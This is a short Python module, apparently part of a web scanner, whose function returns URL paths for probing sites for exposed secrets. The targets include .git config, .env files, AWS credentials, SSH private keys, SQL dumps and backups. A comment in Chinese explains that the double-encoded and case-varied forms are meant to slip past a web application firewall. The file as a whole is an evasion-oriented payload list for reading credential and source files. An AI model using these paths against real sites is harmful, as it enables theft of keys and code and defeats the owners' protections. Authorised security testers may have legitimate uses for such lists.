"""Paths probed for exposed metadata."""


def generate(n: int = 20) -> list[str]:
    # 双重编码 / 大小写 / 尾斜杠，让 WAF 解 1 轮后不含 /.git
    forms = [
        "/%252egit/config", "/.GIT/config", "/.Git/HEAD", "/.git/HEAD",
        "/.EnV", "/%252eenv", "/.svn/ENTRIES", "/.DS_STORE",
        "/.aws/CREDENTIALS", "/.ssh/ID_RSA", "/BACKUP.zip", "/DUMP.sql",
        "/.%252egit/config", "/.git%252fconfig", "/.ENV%2520",
        "/%252Egit/config", "/.Git/config", "/.sVn/entries",
        "/backup.ZIP", "/.ds_store",
    ]
    return forms[:n]
